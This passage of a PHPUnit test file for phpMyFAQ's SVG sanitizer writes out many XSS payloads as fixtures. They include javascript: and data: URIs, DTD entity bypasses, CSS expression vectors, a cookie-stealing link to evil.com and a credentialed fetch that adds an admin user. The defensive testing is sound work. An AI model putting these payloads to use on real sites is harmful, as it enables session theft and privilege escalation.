        $filePath = $this->testDir . '/embed_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForObjectInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <object data="https://evil.com/payload.html" type="text/html"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/object_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForAppletInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <applet code="Evil.class" codebase="https://evil.com/"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/applet_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForMetaInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <meta http-equiv="refresh" content="0;url=https://evil.com"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/meta_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForBaseInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <base href="https://evil.com/"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/base_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForLinkInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <link rel="stylesheet" href="https://evil.com/evil.css"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/link_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // CSS-based attack vectors
    // =========================================================================

    public function testIsSafeReturnsFalseForStyleJavascriptUrl(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="background: url(javascript:alert(1))"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/style_js_url.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForStyleWithImport(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="@import url('https://evil.com/evil.css')"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/style_import.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForStyleWithBehavior(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="behavior: url(evil.htc)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/style_behavior.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForStyleWithMozBinding(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="-moz-binding: url(evil.xml#xss)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/style_moz_binding.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForStyleExpressionVariant(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="width: expression  (alert(1))"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/style_expression_spaces.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForStyleVbscript(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="background: url(vbscript:alert(1))"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/style_vbscript.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Data URI attack vectors
    // =========================================================================

    public function testIsSafeReturnsFalseForDataUriSvgXml(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <a xlink:href="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIj4=">
                    <circle cx="50" cy="50" r="40"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/data_uri_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForDataUriWithHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
                    <circle cx="50" cy="50" r="40"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/data_uri_href.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForDataUriInImageSrc(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <image xlink:href="data:text/html,<script>alert(1)</script>" width="100" height="100"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/data_uri_image.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // JavaScript URL variations
    // =========================================================================

    public function testIsSafeReturnsFalseForJavascriptUrlMixedCase(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="JaVaScRiPt:alert('XSS')">
                    <circle cx="50" cy="50" r="40"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/js_mixed_case.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForJavascriptUrlWithLeadingWhitespace(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="  javascript:alert('XSS')">
                    <circle cx="50" cy="50" r="40"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/js_leading_whitespace.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForJavascriptUrlInPlainHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="javascript:fetch('/admin/api/user/add',{method:'POST',credentials:'include'})">
                    <text x="10" y="20">Admin Action</text>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/js_fetch_attack.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForJavascriptUrlInXlinkHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <a xlink:href="javascript:document.location='https://evil.com/?c='+document.cookie">
                    <circle cx="50" cy="50" r="40"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/js_cookie_steal.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // XML-based attack vectors
    // =========================================================================

    public function testIsSafeReturnsFalseForXmlProcessingInstruction(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <?php echo '<script>alert(1)</script>'; ?>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/xml_pi.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // DTD custom entities: <!ENTITY j "javascript"> + &j;:alert() bypass
    // =========================================================================

    public function testIsSafeReturnsFalseForDtdEntityEncodedJavascriptUrl(): void
    {
        $maliciousSvg = <<<'SVG'
            <?xml version="1.0"?>
            <!DOCTYPE svg [<!ENTITY j "javascript">]>
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&j;:alert(document.domain)">
                <text x="20" y="40" fill="red">Click me</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/dtd_entity_javascript.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertTrue($this->sanitizer->shouldReject($filePath));
    }

    public function testIsSafeReturnsFalseForMultilineDtdEntityPoC(): void
    {
        $maliciousSvg = <<<'SVG'
            <?xml version="1.0"?>
            <!DOCTYPE svg [
              <!ENTITY j "javascript">
            ]>
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 150">
              <rect width="300" height="150" fill="#c0392b" rx="10"/>
              <a href="&j;:alert('XSS:'+document.domain)">
                <rect x="75" y="70" width="150" height="50" fill="white" rx="8" cursor="pointer"/>
                <text x="150" y="102" text-anchor="middle" fill="#c0392b">Click me</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/dtd_entity_multiline.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSingleQuotedDtdEntity(): void
    {
        $maliciousSvg = <<<'SVG'
            <!DOCTYPE svg [<!ENTITY j 'javascript'>]>
            <svg xmlns="http://www.w3.org/2000/svg">
              <a xlink:href="&j;:alert(1)"><text>Click</text></a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/dtd_entity_single_quoted.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForNestedDtdEntities(): void
    {
        $maliciousSvg = <<<'SVG'
            <!DOCTYPE svg [<!ENTITY a "java"><!ENTITY b "&a;script"><!ENTITY c "&#x26;b;">]>
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&b;:alert(1)"><text>Click</text></a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/dtd_entity_nested.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForDtdEntityContainingMarkup(): void
    {
        $maliciousSvg = <<<'SVG'
            <!DOCTYPE svg [<!ENTITY payload "&#60;script&#62;alert(1)&#60;/script&#62;">]>
            <svg xmlns="http://www.w3.org/2000/svg">
              &payload;
              <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/dtd_entity_markup.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForAnyDoctypeInternalSubset(): void
    {
        $maliciousSvg = <<<'SVG'
            <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [
              <!ENTITY % ext SYSTEM "http://evil.example/evil.dtd">
              %ext;
            ]>
            <svg xmlns="http://www.w3.org/2000/svg"><circle cx="50" cy="50" r="40"/></svg>
            SVG;

        $filePath = $this->testDir . '/dtd_internal_subset.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForExternalDoctypeWithoutInternalSubset(): void
    {
        $safeSvg = <<<'SVG'
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
            <svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/external_doctype.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testDetectIssuesReportsDtdEntityJavascriptUrl(): void
    {
        $maliciousSvg = <<<'SVG'
            <!DOCTYPE svg [<!ENTITY j "javascript">]>
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&j;:alert(1)"><text>Click</text></a>
            </svg>
            SVG;

        $issues = $this->sanitizer->detectIssues($maliciousSvg);

        $this->assertNotEmpty($issues);
        $this->assertStringContainsString('javascript', implode("\n", $issues));
        $this->assertStringContainsString('DOCTYPE', implode("\n", $issues));
    }

    public function testSanitizeRemovesDtdEntityJavascriptUrls(): void
    {
        $maliciousSvg = <<<'SVG'
            <?xml version="1.0"?>
            <!DOCTYPE svg [<!ENTITY j "javascript">]>
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&j;:alert(document.domain)">
                <text x="20" y="40" fill="red">Click me</text>
              </a>
              <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_dtd_entity.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('DOCTYPE', $sanitizedContent);
        $this->assertStringNotContainsString('ENTITY', $sanitizedContent);
        $this->assertStringNotContainsString('&j;', $sanitizedContent);
        $this->assertStringNotContainsString('javascript', $sanitizedContent);
        $this->assertStringNotContainsString('alert', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Sanitize method: verifying dangerous content is properly stripped
    // =========================================================================

    public function testSanitizeRemovesAnimateElements(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" fill="blue"/>
                <animate attributeName="href" values="javascript:alert(1)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_animate.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('animate', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesSetElements(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" fill="blue"/>
                <set attributeName="onload" to="alert(1)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_set.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('<set', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesUseElements(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <circle cx="50" cy="50" r="40" fill="blue"/>
                <use xlink:href="https://evil.com/malicious.svg#payload"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_use.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('<use', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRejectsEntityEncodedAttributeName(): void
    {
        // Entity-encoded onload via &#111;&#110;&#108;&#111;&#97;&#100;
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" &#111;&#110;&#108;&#111;&#97;&#100;="alert(1)">
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_entity_onload.svg';
        file_put_contents($filePath, $maliciousSvg);

        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testSanitizeRemovesIframeElements(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" fill="blue"/>
                <iframe src="https://evil.com"></iframe>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_iframe.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('iframe', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesDataUriFromHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
                    <circle cx="50" cy="50" r="40" fill="blue"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_data_uri.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('data:', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesMixedCaseJavascriptUrl(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="JaVaScRiPt:alert(1)">
                    <circle cx="50" cy="50" r="40" fill="blue"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_mixed_case_js.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('javascript', strtolower($sanitizedContent));
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesStyleWithExpression(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="background: expression(alert('XSS'))"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_style_expression.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('expression', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    // =========================================================================
    // detectIssues() method thorough testing
    // =========================================================================

    public function testDetectIssuesFindsEntityEncodedJavascript(): void
    {
        $content = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">
                <text>Click</text>
              </a>
            </svg>
            SVG;

        $issues = $this->sanitizer->detectIssues($content);
        $this->assertNotEmpty($issues);
    }

    public function testDetectIssuesFindsMultipleProblems(): void
    {
        $content = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
                <script>evil()</script>
                <foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><div>x</div></body></foreignObject>
                <a href="javascript:alert(2)"><circle r="10"/></a>
            </svg>
            SVG;

        $issues = $this->sanitizer->detectIssues($content);
        $this->assertGreaterThanOrEqual(4, count($issues));
    }

    public function testDetectIssuesFindsAnimateElement(): void
    {
        $content = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <animate attributeName="href" values="javascript:alert(1)"/>
            </svg>
            SVG;

        $issues = $this->sanitizer->detectIssues($content);
        $this->assertNotEmpty($issues);

        $foundAnimate = false;
        foreach ($issues as $issue) {
            if (str_contains($issue, 'animate')) {
                $foundAnimate = true;
                break;
            }
        }
        $this->assertTrue($foundAnimate, 'Should detect animate element as dangerous');
    }

    public function testDetectIssuesFindsDataUri(): void
    {
        $content = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <a xlink:href="data:text/html,<script>alert(1)</script>">
                    <circle r="10"/>
                </a>
            </svg>
            SVG;

        $issues = $this->sanitizer->detectIssues($content);
        $this->assertNotEmpty($issues);
    }

    // =========================================================================
    // Safe SVG allowlist tests (should pass as safe)
    // =========================================================================

    public function testIsSafeReturnsTrueForSvgWithGradients(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
                <defs>
                    <linearGradient id="grad1" x1="0%" y1="0%" x2="100%" y2="0%">
                        <stop offset="0%" style="stop-color:rgb(255,255,0);stop-opacity:1"/>
                        <stop offset="100%" style="stop-color:rgb(255,0,0);stop-opacity:1"/>
                    </linearGradient>
                </defs>
                <circle cx="50" cy="50" r="40" fill="url(#grad1)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_gradient.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForSvgWithText(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 100">
                <text x="10" y="50" font-family="Arial" font-size="24" fill="#333">Hello World</text>
                <text x="10" y="80" font-size="14" fill="blue">
                    <tspan x="10" dy="0">Line 1</tspan>
                    <tspan x="10" dy="20">Line 2</tspan>
                </text>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_text.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForSvgWithPaths(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
                <path d="M 10 80 C 40 10, 65 10, 95 80 S 150 150, 180 80" stroke="black" fill="transparent"/>
                <polygon points="50,5 20,99 95,39 5,39 80,99" fill="lime" stroke="purple" stroke-width="2"/>
                <polyline points="0,40 40,40 40,80 80,80 80,120" fill="none" stroke="red"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_paths.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForSvgWithClipPathAndMask(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
                <defs>
                    <clipPath id="clip1">
                        <circle cx="50" cy="50" r="30"/>
                    </clipPath>
                    <mask id="mask1">
                        <rect width="100" height="100" fill="white"/>
                        <circle cx="50" cy="50" r="20" fill="black"/>
                    </mask>
                </defs>
                <rect width="100" height="100" fill="blue" clip-path="url(#clip1)"/>
                <rect width="100" height="100" fill="red" mask="url(#mask1)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_clippath_mask.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForSvgWithFilters(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">
                <defs>
                    <filter id="blur1">
                        <feGaussianBlur in="SourceGraphic" stdDeviation="5"/>
                    </filter>
                    <filter id="shadow1">
                        <feOffset in="SourceGraphic" dx="5" dy="5" result="offset"/>
                        <feGaussianBlur in="offset" stdDeviation="3" result="blur"/>
                        <feMerge>
                            <feMergeNode in="blur"/>
                            <feMergeNode in="SourceGraphic"/>
                        </feMerge>
                    </filter>
                </defs>
                <circle cx="100" cy="100" r="50" fill="blue" filter="url(#blur1)"/>
                <rect x="50" y="50" width="80" height="80" fill="red" filter="url(#shadow1)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_filters.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForSvgWithSafeAnchor(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 100">
                <a href="https://www.phpmyfaq.de">
                    <rect x="10" y="10" width="180" height="80" rx="10" fill="#0d6efd"/>
                    <text x="100" y="55" text-anchor="middle" fill="white" font-size="16">Visit phpMyFAQ</text>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_anchor.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForSvgWithTransforms(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">
                <g transform="translate(100,100)">
                    <g transform="rotate(45)">
                        <rect x="-25" y="-25" width="50" height="50" fill="green"/>
                    </g>
                </g>
                <circle cx="100" cy="100" r="5" fill="red" transform="scale(2)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_transforms.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsTrueForComplexSafeSvg(): void
    {
        $safeSvg = <<<SVG
            <?xml version="1.0" encoding="UTF-8"?>
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" width="400" height="300">
                <defs>
                    <radialGradient id="rg1" cx="50%" cy="50%" r="50%">
                        <stop offset="0%" stop-color="#ff0" stop-opacity="1"/>
                        <stop offset="100%" stop-color="#f00" stop-opacity="0.5"/>
                    </radialGradient>
                    <pattern id="pattern1" patternUnits="userSpaceOnUse" width="20" height="20">
                        <circle cx="10" cy="10" r="5" fill="#ccc"/>
                    </pattern>
                    <marker id="arrow" markerWidth="10" markerHeight="10" refX="5" refY="5" orient="auto">
                        <path d="M 0 0 L 10 5 L 0 10 z" fill="black"/>
                    </marker>
                </defs>
                <title>Complex Safe SVG</title>
                <desc>A complex SVG with many safe elements for testing</desc>
                <g id="layer1" opacity="0.9">
                    <rect x="10" y="10" width="380" height="280" rx="15" fill="url(#pattern1)" stroke="#999" stroke-width="2"/>
                    <ellipse cx="200" cy="150" rx="100" ry="60" fill="url(#rg1)"/>
                    <line x1="50" y1="250" x2="350" y2="250" stroke="black" stroke-width="2" marker-end="url(#arrow)"/>
                    <path d="M 50 200 Q 200 100 350 200" fill="none" stroke="blue" stroke-width="3" stroke-dasharray="10,5"/>
                </g>
                <switch>
                    <text systemLanguage="en" x="200" y="30" text-anchor="middle" font-size="18" fill="#333">English Title</text>
                    <text x="200" y="30" text-anchor="middle" font-size="18" fill="#333">Default Title</text>
                </switch>
                <a href="https://example.com">
                    <text x="200" y="290" text-anchor="middle" font-size="12" fill="blue" text-decoration="underline">Link</text>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/complex_safe.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Edge cases and boundary conditions
    // =========================================================================

    public function testIsSafeReturnsFalseForEmptyFile(): void
    {
        $filePath = $this->testDir . '/empty.svg';
        file_put_contents($filePath, '');

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizePreservesSvgAfterCleanup(): void
    {
        // SVG with both safe and malicious content; after sanitize the SVG structure should remain
        $mixedSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')" viewBox="0 0 100 100">
                <circle cx="50" cy="50" r="40" fill="blue" onclick="alert('click')"/>
                <script>document.cookie</script>
                <rect x="10" y="10" width="20" height="20" fill="red"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/mixed_content.svg';
        file_put_contents($filePath, $mixedSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringContainsString('<svg', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
        $this->assertStringContainsString('rect', $sanitizedContent);
        $this->assertStringNotContainsString('script', $sanitizedContent);
        $this->assertStringNotContainsString('onload', $sanitizedContent);
        $this->assertStringNotContainsString('onclick', $sanitizedContent);
        $this->assertStringNotContainsString('alert', $sanitizedContent);
    }

    public function testSanitizeReturnsFalseForFileContainingOnlySvgTagThatGetsStripped(): void
    {
        // Edge case: all content is malicious, stripping everything might remove <svg> too
        $maliciousSvg = <<<SVG
            <script>alert(1)</script>
            SVG;

        $filePath = $this->testDir . '/no_svg_tag.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->sanitize($filePath));
    }

    // =========================================================================
    // Privilege escalation PoC variants
    // =========================================================================

    public function testIsSafeReturnsFalseForFetchApiAttack(): void
    {
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 500 300">
              <rect width="500" height="300" fill="#f8f9fa"/>
